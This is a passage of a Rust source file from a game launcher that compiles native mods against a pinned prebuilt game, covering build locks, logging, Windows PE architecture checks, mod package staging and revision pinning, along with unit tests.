//! Native mods compile against the pinned prebuilt game with the managed Rust toolchain.
//! Function-replacement mixins copy target functions from pinned source into a patch library.
//! Native code runs with the player's rights and is not sandboxed.
use crate::backend;
use crate::i18n::{tr, trf};
use crate::instances::Instance;
use crate::rust_toolchain::{self, Toolchain};
use sha2::{Digest, Sha256};
use std::fs;
use std::io::{Read, Seek, SeekFrom, Write};
use std::path::{Path, PathBuf};
use std::process::{Command, Stdio};
use std::sync::atomic::{AtomicBool, Ordering};

use horizon_platform::mod_package::dependencies;
use horizon_platform::mod_package::mod_surface;

mod api;
mod api_route;
mod approval;
mod planning;
pub use planning::{routes, update_check, UpdateCheck};
mod crates;
mod culprit;
mod diagnostics;
mod internals;
mod internals_sync;
mod recovery;
pub use recovery::Recovery;
mod registry_compile;
mod registry_generate;
mod registry_inventory;
mod registry_lock;
mod registry_plan;
mod registry_runtime;
mod registry_rustc;
mod renames;
mod stopped;
pub use internals_sync::{pinned_catalog_with_modules, DiscoveryCatalog};
pub mod fit;
mod isolate;
mod mixins_patch;
mod package;
mod patch;
mod picker;
mod pipe;
mod prebuilt;
pub mod prepare_first;
pub mod sdk_cache;

pub(crate) use isolate::needing;
pub use isolate::{LeftOut, Why};
pub use picker::{Route, Routes};
pub(crate) use prebuilt::RULES;
pub use prebuilt::{compiling as compiling_mod, Refusal};
pub use registry_inventory::Inventory as RegistryInventory;
use stopped::Stopped;

// Settings and logs are shared by native-build and diagnostics tests.
#[cfg(test)]
pub(crate) static TEST_STATE: std::sync::Mutex<()> = std::sync::Mutex::new(());

const PREFIX: &str = "native-";
// A staging change invalidates both installed builds and patched-source snapshots.
const STAGING: &str = "area-aware-mixins-input-v1";
pub const MIXINS_REV: &str = horizon_platform::mod_package::mixins_tool::REV;

/// `native-build --mixins-from-source`: this process builds the horizon-mixins tool from its
/// pinned source and never looks for the prebuilt one, so CI keeps that path proven.
pub fn mixins_from_source(on: bool) {
    mixins_patch::FROM_SOURCE.store(on, std::sync::atomic::Ordering::Relaxed);
}

/// Native mods use the SDK's optimized compilation settings.
#[derive(
    Clone,
    Copy,
    Debug,
    Default,
    PartialEq,
    Eq,
    serde::Serialize,
    serde::Deserialize,
    clap::ValueEnum,
)]
#[serde(rename_all = "kebab-case")]
pub enum Profile {
    #[default]
    Optimized,
}
impl Profile {
    pub fn name(self) -> &'static str {
        "optimized"
    }
    fn cargo(self) -> (&'static str, &'static [&'static str]) {
        ("release", &[])
    }
}

/// What a native build compiles: the game the player plays, or the headless engine a dedicated
/// server runs (`horizon-engine`, docs/server.md). Both build the same source with the same
/// mixins. The server uses `--no-default-features` (no audio or controllers), a separate cache,
/// and a standalone runtime folder outside the managed versions.
#[derive(Clone, Copy, Debug, Default, PartialEq, Eq)]
pub enum Target {
    /// The game: `horizon-client` as the release ships it.
    #[default]
    Client,
    /// The headless engine: the same binary without the default features, installed and
    /// exported as `horizon-engine`.
    Server,
}

impl Target {
    pub fn name(self) -> &'static str {
        match self {
            Self::Client => "client",
            Self::Server => "server",
        }
    }

    fn directory(self, version: &str) -> PathBuf {
        match self {
            Self::Client => backend::version_dir(version),
            Self::Server => root().join("server-builds").join(version),
        }
    }

    /// The name the built binary is installed under: the game's own, the engine's
    /// (`horizon-engine`, docs/server.md).
    fn binary(self) -> String {
        match self {
            Self::Client => backend::CLIENT.into(),
            Self::Server => format!("horizon-engine{}", std::env::consts::EXE_SUFFIX),
        }
    }
}

/// The platform the game's source will be compiled for. On Windows this follows the installed
/// game's executable, not the PC's native architecture; the launcher must have a matching managed
/// host toolchain before any compilation starts.
#[derive(Clone, Copy, Debug, Default, PartialEq, Eq)]
struct BuildPlatform {
    target: Option<&'static str>,
    machine: Option<u16>,
}

impl BuildPlatform {
    fn cache_key(self) -> Option<&'static str> {
        match self.target {
            // Rebuild rather than reuse a build published without its GNU runtime libraries.
            Some(rust_toolchain::WINDOWS_X64_TARGET) => Some("windows-x64-gnu-runtime-v1"),
            target => target,
        }
    }
}

fn platform_for_game(base: &str) -> Result<BuildPlatform, String> {
    if std::env::consts::OS != "windows" {
        return Ok(BuildPlatform::default());
    }
    let executable = backend::version_dir(base).join(backend::CLIENT);
    let machine = pe_machine(&executable).map_err(|error| {
        trf(
            "Could not read {name}: {error}",
            &[
                ("name", &executable.display().to_string()),
                ("error", &error),
            ],
        )
    })?;
    let selected_target = rust_toolchain::windows_target_for_machine(machine).ok_or_else(|| {
        architecture_mismatch(&format!("PE machine 0x{machine:04x}"), "x64 or ARM64")
    })?;
    let Some(host) = rust_toolchain::host() else {
        return Err(architecture_mismatch(
            windows_architecture(selected_target),
            std::env::consts::ARCH,
        ));
    };
    windows_build_platform(machine, host.target)
}

fn windows_build_platform(machine: u16, host_target: &str) -> Result<BuildPlatform, String> {
    let target = rust_toolchain::windows_target_for_machine(machine).ok_or_else(|| {
        architecture_mismatch(&format!("PE machine 0x{machine:04x}"), "x64 or ARM64")
    })?;
    if rust_toolchain::windows_target_for_host(host_target, machine).is_none() {
        return Err(architecture_mismatch(
            windows_architecture(target),
            windows_architecture(host_target),
        ));
    }
    Ok(BuildPlatform {
        target: Some(target),
        machine: Some(machine),
    })
}

fn architecture_mismatch(game: &str, toolchain: &str) -> String {
    trf(
        "Native mods require supported Windows architectures that match. Game: {game_arch}; build toolchain: {toolchain_arch}.",
        &[("game_arch", game), ("toolchain_arch", toolchain)],
    )
}

fn windows_architecture(target: &str) -> &'static str {
    match target {
        rust_toolchain::WINDOWS_X64_TARGET => "x64",
        rust_toolchain::WINDOWS_ARM64_TARGET => "ARM64",
        _ => unreachable!(),
    }
}

/// Reads the COFF machine from a Windows PE executable after validating its two signatures.
pub(crate) fn pe_machine(path: &Path) -> Result<u16, String> {
    let mut file = fs::File::open(path).map_err(|error| error.to_string())?;
    let mut dos = [0; 64];
    file.read_exact(&mut dos)
        .map_err(|error| error.to_string())?;
    if &dos[..2] != b"MZ" {
        return Err("missing DOS MZ signature".into());
    }
    let pe_offset = u32::from_le_bytes(dos[0x3c..0x40].try_into().unwrap()) as u64;
    file.seek(SeekFrom::Start(pe_offset))
        .map_err(|error| error.to_string())?;
    let mut header = [0; 6];
    file.read_exact(&mut header)
        .map_err(|error| error.to_string())?;
    if &header[..4] != b"PE\0\0" {
        return Err("missing PE signature".into());
    }
    Ok(u16::from_le_bytes([header[4], header[5]]))
}

/// What a native build was made from, kept per profile in `native/built.json` after it compiled:
/// what the next build is compared with to say what changed.
/// What a build is going to do, said before it starts.
#[derive(Clone, Debug, PartialEq, Eq)]
pub enum Plan {
    /// The build already exists: nothing compiles.
    UpToDate,
    /// The mods compile against the prebuilt game (arismoko/horizon#589); the game doesn't compile.
    Prebuilt,
}

impl Plan {
    pub fn label(&self) -> String {
        match self {
            Self::UpToDate => tr("Up to date (no build needed)").into(),
            Self::Prebuilt => tr("Prebuilt game: only the mods compile").into(),
        }
    }
}

/// What a cargo output line says about the compile.
#[derive(Clone, Debug, PartialEq, Eq)]
pub enum Cargo {
    /// `Compiling name vX`: a crate started.
    Compiling(String),
    /// Cargo's progress bar, `Building [===>   ] 12/430: names`: units done, and in all.
    Progress(usize, usize),
}

/// `line` without terminal escape sequences (`ESC [ ... letter`).
fn without_escapes(line: &str) -> String {
    let mut plain = String::new();
    let mut chars = line.chars().peekable();
    while let Some(c) = chars.next() {
        if c == '\x1b' {
            if chars.peek() == Some(&'[') {
                for d in chars.by_ref() {
                    if d.is_ascii_alphabetic() {
                        break;
                    }
                }
            }
        } else {
            plain.push(c);
        }
    }
    plain
}

/// Cargo's events in one line of its standard error. With `CARGO_TERM_PROGRESS_WHEN=always` the
/// progress bar is redrawn with carriage returns, so a line holds several pieces.
pub fn parse_cargo(line: &str) -> Vec<Cargo> {
    let mut out = Vec::new();
    for piece in without_escapes(line).split('\r') {
        let piece = piece.trim();
        if let Some(name) = piece.strip_prefix("Compiling ") {
            out.push(Cargo::Compiling(
                name.split_whitespace().next().unwrap_or(name).to_owned(),
            ));
        } else if let Some(bar) = piece.strip_prefix("Building [") {
            let counts = bar.split_once("] ").map(|(_, rest)| rest).unwrap_or("");
            let counts = counts.split(':').next().unwrap_or("");
            if let Some((done, total)) = counts.split_once('/') {
                if let (Ok(done), Ok(total)) = (done.trim().parse(), total.trim().parse()) {
                    out.push(Cargo::Progress(done, total));
                }
            }
        }
    }
    out
}

/// What of `line` the build log keeps: all of it but cargo's progress bar, whose redraws are
/// separated by carriage returns and may be followed on the same line by a real message
/// (`Building [=>] 3/9: a\r\x1b[Kerror[E0425]: ...`). None when nothing else is left.
fn log_text(line: &str) -> Option<String> {
    let kept: Vec<String> = without_escapes(line)
        .split('\r')
        .filter(|piece| {
            let piece = piece.trim();
            !piece.is_empty() && !piece.starts_with("Building [")
        })
        .map(str::to_owned)
        .collect();
    (!kept.is_empty()).then(|| kept.join("\n"))
}

/// Whether an installed version is a native-mods build.
pub fn is_native(version: &str) -> bool {
    version.starts_with(PREFIX)
}

pub(crate) fn root() -> PathBuf {
    backend::build_dir().join("native")
}

/// The build's log, kept until the next build.
pub fn log_path() -> PathBuf {
    root().join("build.log")
}

/// Makes the build log fresh for a new attempt: its folder made, the last build's log
/// emptied. The error says why it couldn't, so the Build log page can show it instead of
/// the old file's contents.
pub fn clear_log() -> Result<(), String> {
    fs::create_dir_all(root()).map_err(|e| e.to_string())?;
    fs::write(log_path(), "").map_err(|e| format!("{}: {e}", log_path().display()))?;
    if let Err(error) = fs::remove_dir_all(root().join("compile-diagnostics")) {
        if error.kind() != std::io::ErrorKind::NotFound {
            log_warning(&error.to_string());
        }
    }
    Ok(())
}

/// Starts a build attempt's log from the window: [`clear_log`] under the build lease, so a
/// build or cleanup already holding it keeps its log, result included (#18469). `Ok(false)`
/// when one does: the attempt waits for it and starts its log once it has the lease.
pub fn begin_log() -> Result<bool, String> {
    match crate::native_cache::Cache::acquire(&backend::build_dir()) {
        Err(crate::native_cache::Error::Busy) => Ok(false),
        // Any other failure is the build's to report; the log is still this attempt's.
        _lease => clear_log().map(|()| true),
    }
}

/// Appends `message` (with a newline) to the build log, so a failure that happens before any
/// command runs is still recorded.
pub fn append_log(message: &str) -> Result<(), String> {
    fs::create_dir_all(root()).map_err(|e| format!("{}: {e}", root().display()))?;
    let mut log = fs::OpenOptions::new()
        .create(true)
        .append(true)
        .open(log_path())
        .map_err(|e| format!("{}: {e}", log_path().display()))?;
    writeln!(log, "{message}").map_err(|e| e.to_string())
}

/// Stable step IDs make the planning breakdown comparable between builds and languages.
fn timed(step: &str, since: std::time::Instant) -> Result<(), String> {
    append_log(&trf(
        "{step}: {ms} ms",
        &[
            ("step", step),
            (
                "ms",
                &format!("{:.3}", since.elapsed().as_secs_f64() * 1000.0),
            ),
        ],
    ))
}

/// Records the whole attempt, including selection or export after compilation, once it has the
/// build lease ([`lease`]).
fn logged<T, E: From<String>>(
    said: impl Fn(&E) -> String,
    progress: &dyn Fn(Step),
    build: impl FnOnce(Result<&crate::native_cache::Cache, &str>) -> Result<T, E>,
) -> Result<T, E> {
    match lease(progress) {
        Ok(cache) => logged_then(said, cache, build, |result| result, clean_up),
        Err(cancelled) => Err(cancelled.into()),
    }
}

/// The build lease, waited for while another build, a cache cleanup or Settings → Storage holds
/// it: the build says what it waits for, and Stop ends the wait with [`CANCELLED`] (#19294). Any
/// other failure only stops cleanup for explicit builds, and is theirs to tell: automatic
/// selection requires a held cache for its catalog and can refuse instead of accessing an
/// unsafe tree.
fn lease(progress: &dyn Fn(Step)) -> Result<Result<crate::native_cache::Cache, String>, String> {
    let mut waiting = false;
    loop {
        match crate::native_cache::Cache::acquire(&backend::build_dir()) {
            // Stop pressed as the holder let go still ends the build here, before anything.
            Ok(cache) => {
                check_cancelled()?;
                return holding_cargo_home(cache, progress);
            }
            Err(crate::native_cache::Error::Busy) => {}
            Err(error) => return Ok(Err(cache_error(error))),
        }
        if !waiting {
            waiting = true;
            progress(Step::Busy);
        }
        check_cancelled()?;
        std::thread::sleep(std::time::Duration::from_millis(100));
    }
}

/// The build lease `cache`, also holding the moved Cargo home when this build folder's builds run
/// Cargo there (#16702): every build folder of the account shares that home, so another one's
/// Storage clear or eviction must leave it while this build lasts. The build lets go of it before
/// its own cleanup ([`logged_then`]). A cleanup deleting it right now is waited for, as the lease
/// is; a home that can't be locked is told as a lease that can't be taken.
fn holding_cargo_home(
    cache: crate::native_cache::Cache,
    progress: &dyn Fn(Step),
) -> Result<Result<crate::native_cache::Cache, String>, String> {
    let mut waiting = false;
    loop {
        match crate::rust_toolchain::share_moved_cargo_home() {
            Ok(home) => return Ok(Ok(cache.holding(home))),
            Err(crate::native_cache::Error::Busy) => {}
            Err(error) => return Ok(Err(cache_error(error))),
        }
        if !waiting {
            waiting = true;
            progress(Step::Busy);
        }
        check_cancelled()?;
        std::thread::sleep(std::time::Duration::from_millis(100));
    }
}

/// Stamps shared build caches after an attempt, inside its lease, without evicting.
fn clean_up(cache: &crate::native_cache::Cache) {
    crate::storage::eviction::after_build_logged(cache, log_warning)
}

/// [`logged`] with the `cache` [`lease`] gave, handing the result to `deliver` as soon as it is
/// logged, before `cleanup` runs under the same build lease: the window shows it without waiting
/// for the cleanup (#18669). Returns what `deliver` returned, once the cleanup has ended.
fn logged_then<T, E: From<String>, R>(
    said: impl Fn(&E) -> String,
    cache: Result<crate::native_cache::Cache, String>,
    build: impl FnOnce(Result<&crate::native_cache::Cache, &str>) -> Result<T, E>,
    deliver: impl FnOnce(Result<T, E>) -> R,
    cleanup: impl FnOnce(&crate::native_cache::Cache),
) -> R {
    if let Err(error) = clear_log() {
        return deliver(Err(error.into()));
    }
    if let Err(warning) = &cache {
        log_warning(warning);
    }
    let result = build(cache.as_ref().map_err(String::as_str));
    // The result is written first: the cleanup below can take long on big caches.
    match &result {
        Ok(_) => {
            let _ = append_log("Build completed.");
        }
        Err(error) => {
            let _ = append_log(&format!("The build failed: {}", said(error)));
        }
    }
    let delivered = deliver(result);
    // Keep this build lease through installation/export, including failed builds. It does not
    // exclude independent game starts; automatic trimming can conservatively retain the cache.
    // The cleanup only touches the build caches, never `versions/` where a client build is
    // installed, so a game Build and play starts from the delivered result is out of its reach.
    // Cargo is done by now: the build lets go of the moved Cargo home first, or its own hold would
    // keep the cleanup from ever freeing that home (#16702).
    if let Ok(cache) = cache {
        cleanup(&cache.without_cargo_home());
    }
    delivered
}

/// Runs `run`, a build that hands its result to the given function ([`build_then`]), so that
/// `deliver` gets exactly one result: a panic before the result was handed on still delivers an
/// error, and its message goes to the build log. The window shows "Building" until a result
/// arrives (#18669).
pub fn deliver_once<T>(
    run: impl FnOnce(&dyn Fn(Result<T, Failed>)),
    deliver: impl FnOnce(Result<T, Failed>),
) {
    let deliver = std::cell::Cell::new(Some(deliver));
    let send = |result: Result<T, Failed>| {
        if let Some(deliver) = deliver.take() {
            deliver(result);
        }
    };
    let ran = std::panic::catch_unwind(std::panic::AssertUnwindSafe(|| run(&send)));
    if let Err(panic) = ran {
        let reason = panic
            .downcast_ref::<&str>()
            .copied()
            .or_else(|| panic.downcast_ref::<String>().map(String::as_str))
            .unwrap_or("no message");
        let _ = append_log(&format!("Internal error: {reason}"));
        send(Err(Failed::Other(
            tr("The build stopped on an internal error. The build log has the details.").into(),
        )));
    }
}

/// Dispatch Cargo's discovery-only rustc wrapper before normal launcher startup.
pub fn internals_rustc_wrapper() -> Option<i32> {
    registry_rustc::wrapper().or_else(internals_sync::rustc_wrapper)
}

pub fn sync_internals(
    folder: &Path,
) -> Result<Vec<horizon_platform::mod_package::internals::ListedInternal>, Failed> {
    require_consent()?;
    let _lists = Operation::start();
    internals_sync::check(folder).map_err(|error| Failed::Other(error.to_string()))
}

pub fn cache_error(error: crate::storage::Error) -> String {
    match error {
        crate::native_cache::Error::Busy => {
            tr("A native build or cache cleanup is running. Try again when it finishes.").into()
        }
        crate::native_cache::Error::IncompleteUnit => tr("Native compilation outputs were kept because their executable completeness cannot be proven.").into(),
        crate::native_cache::Error::UnprovenExclusion => tr(
            "An older game build can use this cache without runtime leases.",
        )
        .into(),
        crate::native_cache::Error::Dependent(build) => trf(
            "This version supplies resources to native build {build}. Remove that build first.",
            &[("build", &build)],
        ),
        crate::native_cache::Error::InstanceVersion(instance) => trf(
            "In use by {names}. Pick another version for it first.",
            &[("names", &instance)],
        ),
        crate::native_cache::Error::UnsupportedFilesystem(folder) => {
            crate::refusals::unsupported_filesystem(folder.as_deref(), &backend::data_dir())
        }
        crate::native_cache::Error::Unsafe(path) => {
            crate::refusals::unexpected_entry(&path, &backend::data_dir())
        }
        crate::native_cache::Error::Io(error) => trf(
            "Could not access the native build cache: {error}",
            &[("error", &error.to_string())],
        ),
    }
}

const MANIFEST: &str = "horizon-mixin.toml";
/// A registry download's `horizon-mod.toml` at the `.hmod` package root.
const NATIVE_MANIFEST: &str = horizon_platform::mod_package::manifest::MANIFEST;
/// Where an instance keeps the native mods installed from the registry, `<id>.hmod`, each on or
/// off in `horizon-mods.txt` like any mod.
pub const INSTALLED: &str = horizon_platform::mod_package::mod_list::NATIVE_DIR;

/// The native mods turned on in the game folder `home`, unpacked into a folder [`build`] takes.
/// Each flat `.hmod` passes the registry's shared package boundary; no code is run. Each one in
/// the format from before the SDK is left out ([`warn_legacy`] says so in the build's log).
pub fn installed_mods(home: &Path) -> Result<PathBuf, String> {
    installed_into(home, installed_incoming())
}

/// Only for the staging callback of `build_then`, while it has the build lease. Unpack
/// straight into the pipeline's snapshot, never the folder the window uses for preflight.
pub fn stage_for_build(home: &Path) -> Result<PathBuf, String> {
    installed_into(home, root().join("mods.incoming"))
}

fn installed_into(home: &Path, out: PathBuf) -> Result<PathBuf, String> {
    stage_installed(home, out)?.ok_or_else(|| {
        format!(
            "No native mod is turned on in {}: install one from the Mods page first.",
            home.join(INSTALLED).display()
        )
    })
}

fn installed_incoming() -> PathBuf {
    root().join("installed.incoming")
}

/// Warns in the build log of each native mod in `home` in the format from before the SDK, which
/// [`stage_installed`] left out of the build.
fn warn_legacy(home: &Path) -> Result<(), String> {
    for path in installed_files(home)? {
        if crate::native_status::legacy_format(&path) {
            log_warning(&crate::i18n::trf(
                "{file} is a native mod in the old format and is left out of this build: it needs a version made for the new SDK.",
                &[("file", &path.display().to_string())],
            ));
        }
    }
    Ok(())
}

/// The `.hmod` files installed in `home`. A missing installed-mods folder is the normal
/// no-mods case and reads as an empty list; any other failure to read it or an entry in it
/// is an error naming the folder, so a build never stages zero mods for a damaged folder.
fn installed_files(home: &Path) -> Result<Vec<PathBuf>, String> {
    let folder = home.join(INSTALLED);
    let entries = match fs::read_dir(&folder) {
        Ok(entries) => entries,
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => return Ok(Vec::new()),
        Err(e) => return Err(format!("{}: {e}", folder.display())),
    };
    let mut paths = Vec::new();
    for entry in entries {
        let entry = entry.map_err(|e| format!("{}: {e}", folder.display()))?;
        paths.push(entry.path());
    }
    paths.retain(|p| p.extension().is_some_and(|e| e == "hmod"));
    paths.sort();
    Ok(paths)
}

/// [`installed_mods`] into `out`, which it empties first. A `.hmod` in the format from before the
/// SDK is left out, untouched: no build can take it, and it must not stop the others. So is one
/// that can't be read and is turned off; one turned on, or with no id to tell, stops the build, by name.
pub(crate) fn stage_installed(home: &Path, out: PathBuf) -> Result<Option<PathBuf>, String> {
    clear_incoming(&out)?;
    let mut count = 0;
    for path in installed_files(home)? {
        let bundle = match horizon_platform::mod_package::index::native::Bundle::read(&path) {
            Ok(bundle) => bundle,
            Err(_) if crate::native_status::legacy_format(&path) => continue,
            Err(_)
                if crate::native_status::declared_id(&path)
                    .is_some_and(|id| !crate::browser::java::is_enabled(home, &id)) =>
            {
                continue
            }
            Err(e) => match crate::native_status::retired_inject(&path) {
                Some(id) => {
                    return Err(crate::i18n::trf(
                        "{id} ({file}) uses [[inject]], which was removed: turn it off, or install a version that listens through a typed hook.",
                        &[("id", &id), ("file", &path.display().to_string())],
                    ));
                }
                // Not left out: the build's left-out record and its world guard (`guard_worlds`)
                // are keyed by the manifest id, which this file can't give. The Mods page lists
                // the file, with this error, so it can be removed.
                None => {
                    return Err(crate::i18n::trf(
                        "{file}: {error}\nRemove it on the Mods page, or install a version of it that fixes this, then build again.",
                        &[("file", &path.display().to_string()), ("error", &e)],
                    ));
                }
            },
        };
        if !crate::browser::java::is_enabled(home, &bundle.manifest.id) {
            continue;
        }
        let dir = out.join(&bundle.manifest.id);
        for (name, bytes) in &bundle.files {
            let to = dir.join(name);
            fs::create_dir_all(to.parent().unwrap_or(&dir)).map_err(|e| e.to_string())?;
            fs::write(&to, bytes).map_err(|e| format!("{}: {e}", to.display()))?;
        }
        count += 1;
    }
    if count == 0 {
        return Err(format!(
            "No native mod is turned on in {}: install one from the Mods page first.",
            home.join(INSTALLED).display()
        ));
    }
    fs::create_dir_all(&out).map_err(|e| e.to_string())?;
    Ok(Some(out))
}

/// Don't build with files from an earlier attempt if its snapshot couldn't be removed.
fn clear_incoming(dir: &Path) -> Result<(), String> {
    match fs::remove_dir_all(dir) {
        Ok(()) => Ok(()),
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => Ok(()),
        Err(e) => Err(format!("{}: {e}", dir.display())),
    }
}

/// A validated flat mod project. The package manifest owns identity and build pins.
#[derive(Clone, Debug, PartialEq)]
pub struct Bundle {
    pub manifest: horizon_platform::mod_package::manifest::Manifest,
    pub dir: PathBuf,
}

impl Bundle {
    fn native(&self) -> &horizon_platform::mod_package::manifest::Native {
        self.manifest
            .native
            .as_ref()
            .expect("validated code package")
    }

    /// Whether horizon-mixins reads source to transform the game.
    fn needs_mixins(&self) -> bool {
        !self.native().mixin.is_empty()
            || !self.native().module.is_empty()
            || !self.native().bridge.is_empty()
            || !self.native().state.is_empty()
    }
}

/// The flat native project in `folder`, or the native projects directly inside it.
pub fn bundles(folder: &Path) -> Result<Vec<Bundle>, String> {
    let found = package::checked_bundles(folder)?;
    if found.is_empty() {
        return Err(format!(
            "{} holds no native mod ({NATIVE_MANIFEST} and Cargo.toml).",
            folder.display()
        ));
    }
    Ok(found)
}

/// Generate only registry pins; never compiles source or modifies manifests.
pub fn registry_lock(folder: &Path, update: bool) -> Result<(), String> {
    let bundles = bundles(folder)?;
    if bundles.len() != 1 {
        return Err("native-lock requires one mod folder".into());
    }
    fs::create_dir_all(root()).map_err(|e| e.to_string())?;
    registry_generate::generate(&bundles[0], update)
}

fn scan_bundles(folder: &Path) -> Result<Vec<Bundle>, String> {
    scan_with(folder, bundle_in)
}

fn scan_with(
    folder: &Path,
    mut read: impl FnMut(&Path) -> Result<Option<Bundle>, String>,
) -> Result<Vec<Bundle>, String> {
    if !folder.exists() {
        return Ok(Vec::new());
    }
    if let Some(found) = read(folder)? {
        return Ok(vec![found]);
    }
    let mut dirs: Vec<PathBuf> = fs::read_dir(folder)
        .map_err(|e| format!("Could not read {}: {e}", folder.display()))?
        .flatten()
        .map(|e| e.path())
        .filter(|p| p.is_dir())
        .collect();
    dirs.sort();
    let mut found = Vec::new();
    for dir in dirs {
        found.extend(read(&dir)?);
    }
    Ok(found)
}

pub(crate) fn bundle_in(dir: &Path) -> Result<Option<Bundle>, String> {
    package::read(dir)
}

/// Whether a native mod's dependency `id` names a wasm mod (requested beside the native mods or
/// enabled in the instance) and no native one. Such a dependency crosses targets: the game reaches
/// it, so the build neither links nor stages its crate. The joint resolution of every applicable
/// manifest still checks that it is installed in a matching version.
fn across_targets(
    id: &str,
    requested: &[Bundle],
    enabled: &[horizon_platform::mod_package::selection::SelectedPackage],
) -> bool {
    let native = requested
        .iter()
        .any(|bundle| bundle.manifest.id == id && bundle.manifest.native.is_some());
    let wasm = requested
        .iter()
        .map(|bundle| &bundle.manifest)
        .chain(enabled.iter().map(|source| &source.package.manifest))
        .any(|manifest| manifest.id == id && manifest.wasm.is_some());
    wasm && !native
}

#[cfg(test)]
mod across_target_tests {
    use super::*;
    use horizon_platform::mod_package::manifest::{Dependency, Manifest, Side};
    use horizon_platform::mod_package::{selection::SelectedPackage, Package};

    fn manifest(id: &str, native: bool) -> Manifest {
        let header = format!(
            "id='{id}'\nname='{id}'\nversion='1'\napi='0.2'\ncapabilities=['registries']\n"
        );
        Manifest::parse(&if native {
            format!(
                "{header}[native]\ngame='26.3'\nhorizon='{}'\nmixins='{}'\n",
                "a".repeat(40),
                "b".repeat(40)
            )
        } else {
            format!(
                "{header}[wasm]\nsha512='{}'\ntoolchain='t'\nbuilt_with='t'\n",
                "a".repeat(128)
            )
        })
        .unwrap()
    }

    fn add_dependency(owner: &mut Manifest, id: &str) {
        owner
            .dependencies
            .insert(id.into(), Dependency::Version(semver::VersionReq::STAR));
    }

    fn pins_requiring_map() -> Manifest {
        let mut pins = manifest("pins", true);
        add_dependency(&mut pins, "map");
        pins
    }

    fn failed_patch() -> LeftOut {
        LeftOut {
            id: "broken".into(),
            version: "1".into(),
            why: Why::DidNotBuild(None),
        }
    }

    #[test]
    fn a_failed_patch_leaves_its_wasm_dependents_out_of_the_retry() {
        let broken = manifest("broken", true);
        let mut map = manifest("map", false);
        add_dependency(&mut map, "broken");
        let pins = pins_requiring_map();
        let other = manifest("other", true);
        let mut textures = manifest("textures", false);
        textures.wasm = None;
        add_dependency(&mut textures, "broken");
        let all = [&broken, &map, &pins, &other, &textures];
        let failed = failed_patch();
        let out = isolate::affected(&[failed], &all, Side::Client);
        let kept: Vec<_> = all
            .into_iter()
            .filter(|m| !out.iter().any(|o| o.id == m.id))
            .collect();
        dependencies::resolve_manifests(&kept, Side::Client, &dependencies::Overrides::default())
            .unwrap();
        assert_eq!(kept.iter().map(|m| &m.id).collect::<Vec<_>>(), [&other.id]);
    }

    #[test]
    fn a_new_wasm_requirement_stops_the_retry_before_it_can_drop_another_mod() {
        let mut map = manifest("map", false);
        let pins = pins_requiring_map();
        let broken = failed_patch();
        let observed = isolate::Requirements::default();
        let attempt = |map: &Manifest| {
            observed.check([map].into_iter())?;
            Ok::<_, String>(isolate::affected(
                std::slice::from_ref(&broken),
                &[map, &pins],
                Side::Client,
            ))
        };
        assert_eq!(attempt(&map).unwrap(), std::slice::from_ref(&broken));
        add_dependency(&mut map, "broken");
        assert!(attempt(&map).is_err());
    }

    #[test]
    fn changing_a_wasm_requirement_cannot_reuse_a_build_with_the_wrong_patches() {
        let mut map = manifest("map", false);
        let pins = pins_requiring_map();
        let failed = failed_patch();
        let before = isolate::cross_target_key(&[&map, &pins], Side::Client);
        add_dependency(&mut map, "broken");
        let after = isolate::cross_target_key(&[&map, &pins], Side::Client);
        let gone = isolate::affected(&[failed], &[&map, &pins], Side::Client);
        assert!(gone.iter().any(|m| m.id == "pins"));
        assert_ne!(before, after);
    }

    #[test]
    fn only_a_wasm_dependency_with_no_native_namesake_crosses_targets() {
        let bundle = |id, native| Bundle {
            manifest: manifest(id, native),
            dir: PathBuf::new(),
        };
        let requested = [bundle("mekanism", true), bundle("ae2", false)];
        let enabled = [SelectedPackage {
            path: PathBuf::new(),
            package: std::sync::Arc::new(Package {
                manifest: manifest("enabled_wasm", false),
                icon: None,
                layouts: Default::default(),
            }),
        }];
        assert!(across_targets("ae2", &requested, &enabled));
        assert!(across_targets("enabled_wasm", &requested, &enabled));
        assert!(!across_targets("mekanism", &requested, &enabled));
        // A missing mod is no wasm mod: it stays in the graph and the build names it missing.
        assert!(!across_targets("missing", &requested, &enabled));
    }
}

fn is_revision(text: &str) -> bool {
    text.len() == 40 && text.bytes().all(|b| matches!(b, b'0'..=b'9' | b'a'..=b'f'))
}

/// Appends `text` to the build log, the way a compiler warning reads.
fn log_warning(text: &str) {
    if let Ok(mut log) = fs::OpenOptions::new()
        .create(true)
        .append(true)
        .open(log_path())
    {
        let _ = writeln!(log, "warning: {text}");
    }
}

/// The one value the bundles pin for `which` (each mod's `get`), else `fallback`; mods that pin
/// different ones can't be built together, and the error says which.
fn agreed(
    bundles: &[Bundle],
    which: &str,
    get: impl Fn(&Bundle) -> Option<&String>,
    fallback: impl FnOnce() -> Result<String, String>,
) -> Result<String, String> {
    let mut pins: Vec<(&String, &str)> = bundles
        .iter()
        .filter_map(|b| get(b).map(|r| (r, b.manifest.id.as_str())))
        .collect();
    pins.sort();
    let revision = match pins.first() {
        None => fallback()?,
        Some((first, _)) if pins.iter().all(|(r, _)| r == first) => (*first).clone(),
        Some(_) => {
            let list: Vec<String> = pins
                .iter()
                .map(|(r, id)| format!("{id} → {}", &r[..r.len().min(7)]))
                .collect();
            return Err(format!(
                "These mods were made for different {which} revisions and can't be built together: {}. Install versions made for the same Nightly.",
                list.join(", ")
            ));
        }
    };
    if !is_revision(&revision) {
        return Err(format!(
            "{revision} is not a {which} commit (40 hex digits)."
        ));
    }
    Ok(revision)
}

/// The revision `bundles` build on for `which` when their pins differ: the newest of the pins and
/// `also` (the launcher's own horizon-mixins), by its commit's time (`date`), so no mod gets an
/// older one than it was made for. With one pin or none, it is [`agreed`]'s.
fn newest(
    bundles: &[Bundle],
    which: &str,
    get: impl Fn(&Bundle) -> Option<&String>,
    fallback: impl FnOnce() -> Result<String, String>,
    also: Option<&str>,
    date: impl Fn(&str) -> Result<String, String>,
) -> Result<String, String> {
    let mut pins: Vec<&str> = bundles
        .iter()
        .filter_map(|b| get(b).map(String::as_str))
        .collect();
    pins.sort();
    pins.dedup();
    if pins.len() < 2 {
        return agreed(bundles, which, get, fallback);
    }
    if let Some(bad) = pins.iter().find(|p| !is_revision(p)) {
        return Err(format!("{bad} is not a {which} commit (40 hex digits)."));
    }
    pins.extend(also.filter(|a| !pins.contains(a)));
    let mut dated = Vec::new();
    for pin in pins {
        let when = date(pin).map_err(|e| {
            format!("Can't tell which of the mods' {which} revisions is newest: {e}")
        })?;
        dated.push((when, pin));
    }
    Ok(dated
        .into_iter()
        .max()
